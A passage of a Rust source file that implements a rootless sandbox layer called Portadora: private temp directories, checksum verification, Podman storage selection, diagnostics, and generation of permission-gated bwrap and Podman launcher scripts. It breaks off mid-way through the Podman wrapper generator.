//! Rootless Compatibility Isolation Layer (CIL) under `~/.local/share/portadora/`.
//!
//! Security & architectural guarantees (Blaze SolarEvolution 5.10.2):
//! - Hard root execution block (`ROOT_EXECUTION_BLOCKED` on `euid == 0`).
//! - Zero host pollution: zero `/usr`, `/etc`, `/var/lib/rpm`, or `/var/lib/flatpak` writes.
//! - Capability-based Threat Profiles (`permissions.toml` per app: `cli-strict`, `cli-net`, `gui-standard`).
//! - `--clearenv` secret isolation + controlled per-run secret injection via `bwrap --args <fd>`
//!   (secrets never touch disk, never appear in `/proc/<pid>/cmdline`, and are redacted from logs).
//! - Streaming download + streaming tar/deb extraction (fixed 64 KiB RAM buffer, 1 GiB cap, 64:1 ratio, `dirfd` TOCTOU guard).
//! - Immutable versions: new versions stage and verify completely BEFORE atomic `current` symlink switch.
//! - Tiered Podman storage backend for Arch Fidelity Mode (`native_overlay` -> `fuse_overlayfs` -> bounded Live ISO `/tmp` VFS).

use crate::aur::curl_https_to_file_bounded;
use crate::elf::{inspect_elf_binary, is_elf_file, query_host_glibc_version, query_host_ldconfig_libs};
use crate::ir::{
    redact_secret_values, require_non_root, sanitize_single_line, validate_pkg_name,
    validate_pkg_version, validate_secret_env_name, AppPermissionManifest, AuditVerdict,
    BuildFingerprint, BuildSystem, ChecksumKind, ElfBinaryReport, InstallStrategy,
    OptimizationProfile, PackageIr, PodmanStorageBackend, PortabilityReport, PortadoraRecord,
    PortadoraRegistry, RequestedStrategy, ThreatProfilePreset,
};
use crate::tar_safe::{
    check_available_disk_space, extract_deb_file_streaming, extract_tar_file_streaming,
    ArchiveLimits,
};
use anyhow::{bail, Context, Result};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use solar_common::persistence::{atomic_write, open_lock};
use solar_common::sha256::sha256_file;
use solar_common::SolarConfig;
use std::collections::{BTreeMap, HashSet};
use std::fs::{self, DirBuilder};
use std::io::Write;
use std::os::unix::fs::{symlink, DirBuilderExt, FileTypeExt, MetadataExt, PermissionsExt};
use std::os::unix::io::{FromRawFd, RawFd};
use std::os::unix::process::CommandExt;
use std::path::{Component, Path, PathBuf};
use std::process::{Command, ExitStatus};
use walkdir::WalkDir;

pub const ARCH_OCI_FQIN: &str = "docker.io/library/archlinux:latest";
const LIVE_ISO_MIN_RAM_MIB_FOR_OCI: u64 = 8192;
const MAX_SOURCE_DOWNLOAD_BYTES: u64 = 768 * 1024 * 1024;
const LIVE_ISO_VFS_MIN_TMP_BYTES: u64 = 1024 * 1024 * 1024; // 1 GiB free on /tmp

fn current_euid() -> u32 {
    unsafe { libc::geteuid() }
}

/// Returns a UID-scoped private `/tmp` directory path for Live ISO Podman VFS storage.
pub fn live_iso_vfs_root() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-podman-store-{}", current_euid()))
}

/// Returns a UID-scoped private `/tmp` runroot directory path for Live ISO Podman VFS storage.
pub fn live_iso_vfs_runroot() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-podman-run-{}", current_euid()))
}

fn live_iso_oci_build_base() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-oci-build-{}", current_euid()))
}

/// Creates or verifies a private `0o700`, non-symlink directory owned by the current effective UID.
fn ensure_private_tmp_dir(path: &Path) -> Result<()> {
    match fs::symlink_metadata(path) {
        Ok(meta) => {
            if meta.file_type().is_symlink() || !meta.is_dir() {
                bail!(
                    "Refusing symlink or non-directory at private temporary path: {}",
                    path.display()
                );
            }
            let euid = current_euid();
            if meta.uid() != euid {
                bail!(
                    "Refusing private temporary path '{}' owned by uid {} (expected {})",
                    path.display(),
                    meta.uid(),
                    euid
                );
            }
            fs::set_permissions(path, fs::Permissions::from_mode(0o700))?;
            Ok(())
        }
        Err(_) => {
            DirBuilder::new()
                .mode(0o700)
                .create(path)
                .with_context(|| format!("failed to create private dir {}", path.display()))?;
            fs::set_permissions(path, fs::Permissions::from_mode(0o700))?;
            Ok(())
        }
    }
}

/// Sanitizes an Arch/AUR version string into a strictly valid OCI tag (`[A-Za-z0-9._-]`, max 120 chars).
pub fn sanitize_oci_tag(ver: &str) -> String {
    let mut cleaned: String = ver
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-') {
                c
            } else {
                '_'
            }
        })
        .collect();
    while cleaned.starts_with('.') || cleaned.starts_with('-') {
        cleaned.remove(0);
    }
    cleaned.truncate(120);
    if cleaned.is_empty() {
        "latest".to_string()
    } else {
        cleaned
    }
}

/// Volatile memory zeroizer for temporary secret buffers.
fn zeroize_bytes(buf: &mut [u8]) {
    for b in buf.iter_mut() {
        unsafe {
            std::ptr::write_volatile(b, 0);
        }
    }
    std::sync::atomic::compiler_fence(std::sync::atomic::Ordering::SeqCst);
}

/// RAII container that deterministically zeroizes all in-memory secret strings on drop (including early `?` returns).
struct SecretPairsGuard(Vec<(String, String)>);

impl Drop for SecretPairsGuard {
    fn drop(&mut self) {
        for (_, v) in &mut self.0 {
            unsafe {
                zeroize_bytes(v.as_bytes_mut());
            }
        }
    }
}

/// Strictly validates a host runtime UNIX socket under `XDG_RUNTIME_DIR`:
/// - `xrd` must be non-empty, absolute, and NUL-free.
/// - `sock_name` must be a single safe filename (`^[A-Za-z0-9._-]{1,128}$`, never `.`, `..`, `/`, `\`, `,`).
/// - The resolved path must exist, MUST NOT be a symlink, and MUST be a real UNIX domain socket (`is_socket()`).
/// Prevents `WAYLAND_DISPLAY=""` or `"."` from bind-mounting the entire host `$XDG_RUNTIME_DIR` (D-Bus/SSH/GPG).
pub fn resolve_safe_runtime_socket(xrd: &str, sock_name: &str) -> Option<(PathBuf, String)> {
    if xrd.is_empty()
        || xrd.contains('\0')
        || xrd.contains(',')
        || !Path::new(xrd).is_absolute()
    {
        return None;
    }
    if sock_name.is_empty()
        || sock_name.len() > 128
        || sock_name == "."
        || sock_name == ".."
        || !sock_name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
    {
        return None;
    }
    let candidate = PathBuf::from(xrd).join(sock_name);
    let meta = fs::symlink_metadata(&candidate).ok()?;
    if meta.file_type().is_symlink() || !meta.file_type().is_socket() {
        return None;
    }
    Some((candidate, sock_name.to_string()))
}

/// Spawns a background feeder writing `payload` into `write_fd` and closing `write_fd` on EOF,
/// preventing >64 KiB Linux pipe buffer deadlocks before the reader (`bwrap`) drains `read_fd`.
pub fn write_pipe_payload_async(
    write_fd: RawFd,
    mut payload: Vec<u8>,
) -> std::thread::JoinHandle<std::io::Result<()>> {
    std::thread::spawn(move || {
        // SAFETY: caller transfers exclusive ownership of `write_fd` to this thread.
        let mut writer = unsafe { fs::File::from_raw_fd(write_fd) };
        let res = writer.write_all(&payload);
        zeroize_bytes(&mut payload);
        res
    })
}

#[derive(Debug, Clone)]
pub struct PortadoraPaths {
    pub root_dir: PathBuf,
    pub apps_dir: PathBuf,
    pub sandboxes_dir: PathBuf,
    pub cache_dir: PathBuf,
    pub registry_path: PathBuf,
    pub lock_path: PathBuf,
    pub bin_dir: PathBuf,
    pub desktop_dir: PathBuf,
}

impl PortadoraPaths {
    /// Resolves user paths dynamically from `$XDG_DATA_HOME` / `$HOME` (zero hardcoded `/home/<user>`).
    /// Enforces `require_non_root()` (`ROOT_EXECUTION_BLOCKED`) across CLI, GUI, and default library callers.
    pub fn from_env() -> Result<Self> {
        require_non_root().map_err(|e| anyhow::anyhow!(e))?;
        let home = std::env::var_os("HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .ok_or_else(|| anyhow::anyhow!("HOME environment variable is not set"))?;
        let data_home = std::env::var_os("XDG_DATA_HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .unwrap_or_else(|| home.join(".local/share"));
        Ok(Self::from_roots(
            data_home.join("portadora"),
            home.join(".local/bin"),
            data_home.join("applications"),
        ))
    }

    pub fn from_roots(root_dir: PathBuf, bin_dir: PathBuf, desktop_dir: PathBuf) -> Self {
        Self {
            apps_dir: root_dir.join("apps"),
            sandboxes_dir: root_dir.join("sandboxes"),
            cache_dir: root_dir.join("cache"),
            registry_path: root_dir.join("registry.json"),
            lock_path: root_dir.join(".registry.lock"),
            root_dir,
            bin_dir,
            desktop_dir,
        }
    }

    pub fn ensure_dirs(&self) -> Result<()> {
        for d in [
            &self.root_dir,
            &self.apps_dir,
            &self.sandboxes_dir,
            &self.cache_dir,
            &self.bin_dir,
            &self.desktop_dir,
        ] {
            fs::create_dir_all(d)?;
        }
        Ok(())
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorCheck {
    pub name: String,
    pub ok: bool,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorReport {
    pub overall_ok: bool,
    pub is_live_iso: bool,
    pub mem_available_mib: u64,
    pub root_dir: String,
    pub podman_storage_backend: String,
    pub checks: Vec<DoctorCheck>,
}

pub fn read_mem_available_mib() -> u64 {
    let Ok(txt) = fs::read_to_string("/proc/meminfo") else {
        return 0;
    };
    for line in txt.lines() {
        if let Some(rest) = line.strip_prefix("MemAvailable:") {
            let kb = rest
                .split_whitespace()
                .next()
                .and_then(|s| s.parse::<u64>().ok())
                .unwrap_or(0);
            return kb / 1024;
        }
    }
    0
}

fn current_username() -> String {
    std::env::var("USER")
        .or_else(|_| std::env::var("LOGNAME"))
        .unwrap_or_default()
}

fn has_subid_entry(path: &str, user: &str) -> bool {
    if user.is_empty() {
        return false;
    }
    let Ok(txt) = fs::read_to_string(path) else {
        return false;
    };
    let prefix = format!("{user}:");
    txt.lines().any(|l| l.starts_with(&prefix))
}

/// Checks if a path sits on an `overlay` filesystem (e.g. Fedora Live ISO `LiveOS_rootfs`),
/// where Linux kernel forbids nested overlay-on-overlay mounts (`EINVAL`).
fn path_is_on_overlayfs(path: &Path) -> bool {
    let Ok(mounts) = fs::read_to_string("/proc/mounts") else {
        return false;
    };
    let canon = fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let target = canon.to_string_lossy();
    let mut best_len = 0usize;
    let mut best_fstype = String::new();
    for line in mounts.lines() {
        let mut parts = line.split_whitespace();
        let _dev = parts.next();
        let Some(mp) = parts.next() else { continue };
        let Some(fstype) = parts.next() else { continue };
        let matches = mp == "/"
            || target.as_ref() == mp
            || target.starts_with(&format!("{mp}/"));
        if matches && mp.len() >= best_len {
            best_len = mp.len();
            best_fstype = fstype.to_string();
        }
    }
    best_fstype == "overlay" || best_fstype == "overlayfs"
}

/// Selects the optimal tiered Podman storage backend:
/// 1. `NativeOverlay` on installed Btrfs/ext4 (SELinux Enforcing intact)
/// 2. `FuseOverlayFs` if native rootless overlay fails and `/usr/bin/fuse-overlayfs` exists (SELinux intact)
/// 3. `LiveIsoVfs` ONLY on Live ISO overlayfs where kernel forbids overlay-on-overlay
pub fn detect_podman_storage_backend(paths: &PortadoraPaths) -> PodmanStorageBackend {
    let is_live = SolarConfig::is_live_iso_boot();
    let home_on_overlay = path_is_on_overlayfs(&paths.root_dir)
        || path_is_on_overlayfs(Path::new("/var/tmp"));

    if is_live && home_on_overlay {
        return PodmanStorageBackend::LiveIsoVfs;
    }

    // Probe native rootless overlay first on installed systems
    let native_ok = Command::new("/usr/bin/podman")
        .args(["info", "--format", "{{.Store.GraphDriverName}}"])
        .output()
        .ok()
        .is_some_and(|o| {
            o.status.success()
                && String::from_utf8_lossy(&o.stdout)
                    .trim()
                    .eq_ignore_ascii_case("overlay")
        });
    if native_ok {
        return PodmanStorageBackend::NativeOverlay;
    }

    if Path::new("/usr/bin/fuse-overlayfs").is_file() {
        return PodmanStorageBackend::FuseOverlayFs;
    }

    if is_live {
        PodmanStorageBackend::LiveIsoVfs
    } else {
        PodmanStorageBackend::NativeOverlay
    }
}

fn configure_podman_command(cmd: &mut Command, backend: PodmanStorageBackend) -> Result<()> {
    match backend {
        PodmanStorageBackend::NativeOverlay => Ok(()),
        PodmanStorageBackend::FuseOverlayFs => {
            cmd.args([
                "--storage-driver=overlay",
                "--storage-opt",
                "overlay.mount_program=/usr/bin/fuse-overlayfs",
            ]);
            Ok(())
        }
        PodmanStorageBackend::LiveIsoVfs => {
            let root = live_iso_vfs_root();
            let runroot = live_iso_vfs_runroot();
            ensure_private_tmp_dir(&root)?;
            ensure_private_tmp_dir(&runroot)?;
            cmd.env("TMPDIR", "/tmp");
            cmd.arg("--root")
                .arg(&root)
                .arg("--runroot")
                .arg(&runroot)
                .arg("--storage-driver=vfs");
            Ok(())
        }
    }
}

/// Runs environment readiness diagnostics (`portadora doctor`).
pub fn run_doctor(paths: &PortadoraPaths) -> DoctorReport {
    let user = current_username();
    let is_live = SolarConfig::is_live_iso_boot();
    let mem_mib = read_mem_available_mib();
    let backend = detect_podman_storage_backend(paths);
    let mut checks = Vec::new();

    for (name, bin) in [
        ("bwrap", "/usr/bin/bwrap"),
        ("podman", "/usr/bin/podman"),
        ("curl", "/usr/bin/curl"),
        ("gzip", "/usr/bin/gzip"),
        ("xz", "/usr/bin/xz"),
        ("zstd", "/usr/bin/zstd"),
        ("readelf", "/usr/bin/readelf"),
        ("dnf5", "/usr/bin/dnf5"),
    ] {
        let exists = Path::new(bin).is_file();
        checks.push(DoctorCheck {
            name: name.to_string(),
            ok: exists,
            detail: if exists {
                format!("{bin} ready")
            } else {
                format!("{bin} missing")
            },
        });
    }

    let subuid_ok = has_subid_entry("/etc/subuid", &user);
    let subgid_ok = has_subid_entry("/etc/subgid", &user);
    checks.push(DoctorCheck {
        name: "subuid_subgid".to_string(),
        ok: subuid_ok && subgid_ok,
        detail: if subuid_ok && subgid_ok {
            format!("Subordinate UID/GID ranges active for '{user}'")
        } else {
            format!(
                "Missing /etc/subuid ({subuid_ok}) or /etc/subgid ({subgid_ok}) mapping for '{user}'"
            )
        },
    });

    let userns_val = fs::read_to_string("/proc/sys/user/max_user_namespaces")
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0);
    checks.push(DoctorCheck {
        name: "user_namespaces".to_string(),
        ok: userns_val > 0,
        detail: format!("user.max_user_namespaces={userns_val}"),
    });

    let mut unshare_cmd = Command::new("/usr/bin/podman");
    let podman_unshare_ok = configure_podman_command(&mut unshare_cmd, backend)
        .ok()
        .and_then(|_| unshare_cmd.args(["unshare", "true"]).status().ok())
        .map(|s| s.success())
        .unwrap_or(false);
    checks.push(DoctorCheck {
        name: "podman_rootless_unshare".to_string(),
        ok: podman_unshare_ok,
        detail: if podman_unshare_ok {
            format!("podman unshare true succeeded (storage={})", backend.as_str())
        } else {
            "podman unshare unavailable (Strategy A native bwrap still works)".to_string()
        },
    });

    checks.push(DoctorCheck {
        name: "podman_storage_tier".to_string(),
        ok: true,
        detail: match backend {
            PodmanStorageBackend::NativeOverlay => {
                "Tier 1: native overlay (SELinux Enforcing intact)".to_string()
            }
            PodmanStorageBackend::FuseOverlayFs => {
                "Tier 2: fuse-overlayfs fallback (SELinux Enforcing intact)".to_string()
            }
            PodmanStorageBackend::LiveIsoVfs => format!(
                "Tier 3: Live ISO bounded /tmp VFS fallback ({}; temporary Live ISO SELinux exception logged)",
                live_iso_vfs_root().display()
            ),
        },
    });

    let live_oci_ok = !is_live || mem_mib >= LIVE_ISO_MIN_RAM_MIB_FOR_OCI;
    checks.push(DoctorCheck {
        name: "live_iso_ram_budget".to_string(),
        ok: live_oci_ok,
        detail: if is_live {
            format!(
                "Live ISO active (MemAvailable={} MiB; Arch OCI guard requires >= {} MiB unless --allow-live-ram)",
                mem_mib, LIVE_ISO_MIN_RAM_MIB_FOR_OCI
            )
        } else {
            format!("Installed OS (MemAvailable={} MiB)", mem_mib)
        },
    });

    let overall_ok = checks
        .iter()
        .filter(|c| matches!(c.name.as_str(), "bwrap" | "curl" | "gzip" | "user_namespaces"))
        .all(|c| c.ok);

    DoctorReport {
        overall_ok,
        is_live_iso: is_live,
        mem_available_mib: mem_mib,
        root_dir: paths.root_dir.display().to_string(),
        podman_storage_backend: backend.as_str().to_string(),
        checks,
    }
}

/// Acquires a blocking exclusive advisory lock (`flock(LOCK_EX)`) on `.registry.lock`
/// so concurrent CLI/GUI installs, rollbacks, and removals never race on `registry.json` or `staging`/`current`.
fn acquire_registry_lock(lock_path: &Path) -> Result<fs::File> {
    let file = open_lock(lock_path)?;
    file.lock()
        .with_context(|| format!("failed to acquire exclusive lock on {}", lock_path.display()))?;
    Ok(file)
}

pub fn load_registry(paths: &PortadoraPaths) -> Result<PortadoraRegistry> {
    if !paths.registry_path.exists() {
        return Ok(PortadoraRegistry {
            schema_version: 2,
            packages: BTreeMap::new(),
        });
    }
    if fs::symlink_metadata(&paths.registry_path)?
        .file_type()
        .is_symlink()
    {
        bail!("Refusing to read symlinked registry.json");
    }
    let raw = fs::read_to_string(&paths.registry_path)?;
    let mut reg: PortadoraRegistry = serde_json::from_str(&raw)?;
    if reg.schema_version < 2 {
        reg.schema_version = 2;
    }
    Ok(reg)
}

pub fn save_registry(paths: &PortadoraPaths, reg: &PortadoraRegistry) -> Result<()> {
    paths.ensure_dirs()?;
    if paths.registry_path.exists()
        && fs::symlink_metadata(&paths.registry_path)?
            .file_type()
            .is_symlink()
    {
        bail!("Refusing to overwrite symlinked registry.json");
    }
    let payload = serde_json::to_vec_pretty(reg)?;
    atomic_write(&paths.registry_path, &payload)?;
    Ok(())
}

pub fn save_permission_manifest(path: &Path, manifest: &AppPermissionManifest) -> Result<()> {
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    if path.exists() && fs::symlink_metadata(path)?.file_type().is_symlink() {
        bail!("Refusing to overwrite symlinked permissions.toml");
    }
    let text = toml::to_string_pretty(manifest)?;
    atomic_write(path, text.as_bytes())?;
    Ok(())
}

pub fn load_permission_manifest(path: &Path) -> Result<AppPermissionManifest> {
    if fs::symlink_metadata(path)?.file_type().is_symlink() {
        bail!("Refusing to read symlinked permissions.toml");
    }
    let raw = fs::read_to_string(path)?;
    let manifest: AppPermissionManifest = toml::from_str(&raw)
        .with_context(|| format!("failed to parse {}", path.display()))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    Ok(manifest)
}

/// Verifies a downloaded or local source file against the expected checksum (fail-closed).
pub fn verify_source_checksum(path: &Path, kind: ChecksumKind, expected: &str) -> Result<String> {
    let expected_lower = expected.trim().to_ascii_lowercase();
    let actual = match kind {
        ChecksumKind::Sha256 => sha256_file(path)?,
        ChecksumKind::Sha512 => run_hash_tool("/usr/bin/sha512sum", path)?,
        ChecksumKind::Blake2b => run_hash_tool("/usr/bin/b2sum", path)?,
        ChecksumKind::Sha1 | ChecksumKind::Md5 => {
            bail!("Refused weak checksum algorithm ({kind:?}) during verified install");
        }
        ChecksumKind::Skip | ChecksumKind::Missing => {
            bail!("Refused unverified source (checksum={kind:?}) during install");
        }
    };
    if actual != expected_lower {
        bail!(
            "Checksum mismatch ({kind:?}) for {}: expected {expected_lower}, got {actual}",
            path.display()
        );
    }
    Ok(actual)
}

fn run_hash_tool(tool: &str, path: &Path) -> Result<String> {
    let out = Command::new(tool)
        .arg("--")
        .arg(path)
        .output()
        .with_context(|| format!("failed to run {tool}"))?;
    if !out.status.success() {
        bail!("{tool} failed on {}", path.display());
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let digest = text
        .split_whitespace()
        .next()
        .ok_or_else(|| anyhow::anyhow!("{tool} returned empty output"))?;
    Ok(digest.trim().to_ascii_lowercase())
}

fn shell_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

fn is_safe_locale_str(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 64
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'@'))
}

/// Generates a capability-enforced hardened rootless `bwrap` launcher wrapper:
/// - ALWAYS starts with `--clearenv` (zero default inheritance of `GITHUB_TOKEN`, `AWS_*`, `SSH_AUTH_SOCK`, `LD_*`, D-Bus).
/// - Enforces `--unshare-net` when `manifest.permissions.network == false`.
/// - Binds ONLY `/dev/dri/renderD*` (and `/dev/dri/card*`) when `manifest.permissions.gpu == true`.
/// - Binds Wayland / PipeWire / X11 sockets strictly per `permissions.toml`.
pub fn generate_bwrap_wrapper_script(
    pkgname: &str,
    target_bin: &Path,
    app_root: &Path,
    data_dir: &Path,
    manifest: &AppPermissionManifest,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    let bin_q = shell_single_quote(&target_bin.display().to_string());
    let root_q = shell_single_quote(&app_root.display().to_string());
    let home_q = shell_single_quote(&data_dir.join("home").display().to_string());
    let cfg_q = shell_single_quote(&data_dir.join("config").display().to_string());
    let share_q = shell_single_quote(&data_dir.join("share").display().to_string());
    let cache_q = shell_single_quote(&data_dir.join("cache").display().to_string());

    let net_block = if manifest.permissions.network {
        r#"  --ro-bind-try /etc/resolv.conf /etc/resolv.conf
  --ro-bind-try /etc/hosts /etc/hosts
  --ro-bind-try /etc/nsswitch.conf /etc/nsswitch.conf"#
    } else {
        "  --unshare-net"
    };

    let fs_block = if manifest.permissions.filesystem == "none" {
        "  --tmpfs /home/portadora"
    } else {
        r#"  --bind "$DATA_HOME" /home/portadora
  --bind "$DATA_CFG" /home/portadora/.config
  --bind "$DATA_SHARE" /home/portadora/.local/share
  --bind "$DATA_CACHE" /home/portadora/.cache"#
    };

    let gpu_block = if manifest.permissions.gpu {
        r#"if [ -d /dev/dri ]; then
  BWRAP_ARGS+=(--dir /dev/dri)
  for devnode in /dev/dri/renderD* /dev/dri/card*; do
    if [ -e "$devnode" ]; then
      BWRAP_ARGS+=(--dev-bind "$devnode" "$devnode")
    fi
  done
fi"#
    } else {
        "# GPU access disabled by permissions.toml (gpu = false)"
    };

    let wayland_block = if manifest.permissions.wayland {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [[ "${WAYLAND_DISPLAY:-}" =~ ^[A-Za-z0-9._-]{1,128}$ ]] && [ "${WAYLAND_DISPLAY}" != "." ] && [ "${WAYLAND_DISPLAY}" != ".." ] && [ -S "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ] && [ ! -L "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ]; then
  BWRAP_ARGS+=(
    --dir /run/user/portadora
    --bind "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" "/run/user/portadora/${WAYLAND_DISPLAY}"
    --setenv XDG_RUNTIME_DIR /run/user/portadora
    --setenv WAYLAND_DISPLAY "${WAYLAND_DISPLAY}"
    --setenv GDK_BACKEND wayland
    --setenv MOZ_ENABLE_WAYLAND 1
    --setenv ELECTRON_OZONE_PLATFORM_HINT auto
  )
fi"#
    } else {
        "# Wayland access disabled by permissions.toml (wayland = false)"
    };

    let pipewire_block = if manifest.permissions.pipewire {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [ -S "${XDG_RUNTIME_DIR}/pipewire-0" ] && [ ! -L "${XDG_RUNTIME_DIR}/pipewire-0" ]; then
  BWRAP_ARGS+=(
    --dir /run/user/portadora
    --bind "${XDG_RUNTIME_DIR}/pipewire-0" /run/user/portadora/pipewire-0
    --setenv XDG_RUNTIME_DIR /run/user/portadora
  )
fi"#
    } else {
        "# PipeWire access disabled by permissions.toml (pipewire = false)"
    };

    let x11_block = if manifest.permissions.x11 {
        r#"if [ -n "${DISPLAY:-}" ] && [ -d /tmp/.X11-unix ]; then
  BWRAP_ARGS+=(--ro-bind /tmp/.X11-unix /tmp/.X11-unix --setenv DISPLAY "${DISPLAY}")
fi"#
    } else {
        "# X11 access disabled by permissions.toml (x11 = false)"
    };

    let profile_label = format!("{:?}", manifest.application.profile);

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.10.2) — Capability-Enforced Rootless Launcher
# Threat Profile: {profile_label} (network={}, gpu={}, wayland={}, pipewire={}, x11={}, fs={})
set -euo pipefail
APP_ROOT={root_q}
DATA_HOME={home_q}
DATA_CFG={cfg_q}
DATA_SHARE={share_q}
DATA_CACHE={cache_q}
TARGET_BIN={bin_q}
mkdir -p "$DATA_HOME" "$DATA_CFG" "$DATA_SHARE" "$DATA_CACHE"

SAFE_TERM="${{TERM:-xterm-256color}}"
BWRAP_ARGS=(
  --clearenv
  --unshare-pid
  --unshare-ipc
  --unshare-uts
  --unshare-cgroup-try
  --die-with-parent
  --new-session
  --ro-bind /usr /usr
  --symlink usr/lib /lib
  --symlink usr/lib64 /lib64
  --symlink usr/bin /bin
  --symlink usr/sbin /sbin
  --ro-bind-try /etc/alternatives /etc/alternatives
  --ro-bind-try /etc/ld.so.cache /etc/ld.so.cache
  --ro-bind-try /etc/ssl /etc/ssl
  --ro-bind-try /etc/pki /etc/pki
  --ro-bind-try /etc/ca-certificates /etc/ca-certificates
  --ro-bind-try /etc/fonts /etc/fonts
  --ro-bind-try /etc/localtime /etc/localtime
{net_block}
  --proc /proc
  --dev /dev
  --tmpfs /tmp
  --tmpfs /run
  --ro-bind "$APP_ROOT" "$APP_ROOT"
{fs_block}
  --setenv HOME /home/portadora
  --setenv XDG_CONFIG_HOME /home/portadora/.config
  --setenv XDG_DATA_HOME /home/portadora/.local/share
  --setenv XDG_CACHE_HOME /home/portadora/.cache
  --setenv PATH /usr/local/bin:/usr/bin:/bin
  --setenv TERM "$SAFE_TERM"
)

if [[ "${{LANG:-}}" =~ ^[A-Za-z0-9._@-]{{1,64}}$ ]]; then
  BWRAP_ARGS+=(--setenv LANG "${{LANG}}")
fi
if [[ "${{LC_ALL:-}}" =~ ^[A-Za-z0-9._@-]{{1,64}}$ ]]; then
  BWRAP_ARGS+=(--setenv LC_ALL "${{LC_ALL}}")
fi

{gpu_block}
{wayland_block}
{pipewire_block}
{x11_block}

exec /usr/bin/bwrap "${{BWRAP_ARGS[@]}}" -- "$TARGET_BIN" "$@"
"#,
        manifest.permissions.network,
        manifest.permissions.gpu,
        manifest.permissions.wayland,
        manifest.permissions.pipewire,
        manifest.permissions.x11,
        manifest.permissions.filesystem,
    ))
}

/// Generates a capability-enforced SELinux-compliant rootless `podman` Arch OCI launcher.
/// - On installed systems (`NativeOverlay` / `FuseOverlayFs`): preserves SELinux Enforcing (NO `label=disable`).
/// - On Live ISO (`LiveIsoVfs`): passes bounded `/tmp` storage flags and explicitly documents the Live-only SELinux exception.
pub fn generate_arch_oci_wrapper_script(
    pkgname: &str,
    image_tag: &str,
    exec_cmd: &str,
    sandbox_home: &Path,
    manifest: &AppPermissionManifest,
    backend: PodmanStorageBackend,
) -> Result<String> {
    validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;
    let home_q = shell_single_quote(&sandbox_home.display().to_string());
    let img_q = shell_single_quote(image_tag);
    let cmd_q = shell_single_quote(exec_cmd);

    let vfs_root = live_iso_vfs_root();
    let vfs_runroot = live_iso_vfs_runroot();
    let storage_prefix = match backend {
        PodmanStorageBackend::NativeOverlay => String::new(),
        PodmanStorageBackend::FuseOverlayFs => {
            "  --storage-driver=overlay\n  --storage-opt overlay.mount_program=/usr/bin/fuse-overlayfs\n".to_string()
        }
        PodmanStorageBackend::LiveIsoVfs => format!(
            "  --root {}\n  --runroot {}\n  --storage-driver=vfs\n",
            shell_single_quote(&vfs_root.display().to_string()),
            shell_single_quote(&vfs_runroot.display().to_string()),
        ),
    };

    let tmpdir_line = if backend == PodmanStorageBackend::LiveIsoVfs {
        format!(
            "export TMPDIR=/tmp\nfor _d in {} {}; do\n  if [ -e \"$_d\" ] || [ -L \"$_d\" ]; then\n    if [ -L \"$_d\" ] || [ ! -d \"$_d\" ] || [ ! -O \"$_d\" ]; then\n      echo \"Portadora error: unsafe Live ISO temporary directory $_d\" >&2; exit 1\n    fi\n    chmod 0700 \"$_d\"\n  else\n    mkdir -m 0700 \"$_d\"\n  fi\ndone\n",
            shell_single_quote(&vfs_root.display().to_string()),
            shell_single_quote(&vfs_runroot.display().to_string()),
        )
    } else {
        String::new()
    };

    // SELinux Enforcing preserved on installed systems; label=disable ONLY on Live ISO VFS fallback!
    let selinux_opt = if backend == PodmanStorageBackend::LiveIsoVfs {
        "  --security-opt label=disable\n"
    } else {
        ""
    };

    let net_opt = if manifest.permissions.network {
        ""
    } else {
        "  --network=none\n"
    };

    let fs_mount_opt = if manifest.permissions.filesystem == "none" {
        "  --tmpfs /home/portadora\n"
    } else {
        "  --mount \"type=bind,src=$SANDBOX_HOME,dst=/home/portadora,relabel=private\"\n"
    };

    let gpu_block = if manifest.permissions.gpu {
        r#"if [ -d /dev/dri ]; then
  for devnode in /dev/dri/renderD* /dev/dri/card*; do
    if [ -e "$devnode" ]; then
      PODMAN_ARGS+=(--device "$devnode:$devnode")
    fi
  done
fi"#
    } else {
        "# GPU access disabled by permissions.toml"
    };

    let wayland_block = if manifest.permissions.wayland {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [[ "${WAYLAND_DISPLAY:-}" =~ ^[A-Za-z0-9._-]{1,128}$ ]] && [ "${WAYLAND_DISPLAY}" != "." ] && [ "${WAYLAND_DISPLAY}" != ".." ] && [ -S "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ] && [ ! -L "${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY}" ]; then
  PODMAN_ARGS+=(
    --mount "type=bind,src=${XDG_RUNTIME_DIR}/${WAYLAND_DISPLAY},dst=/run/portadora/${WAYLAND_DISPLAY}"
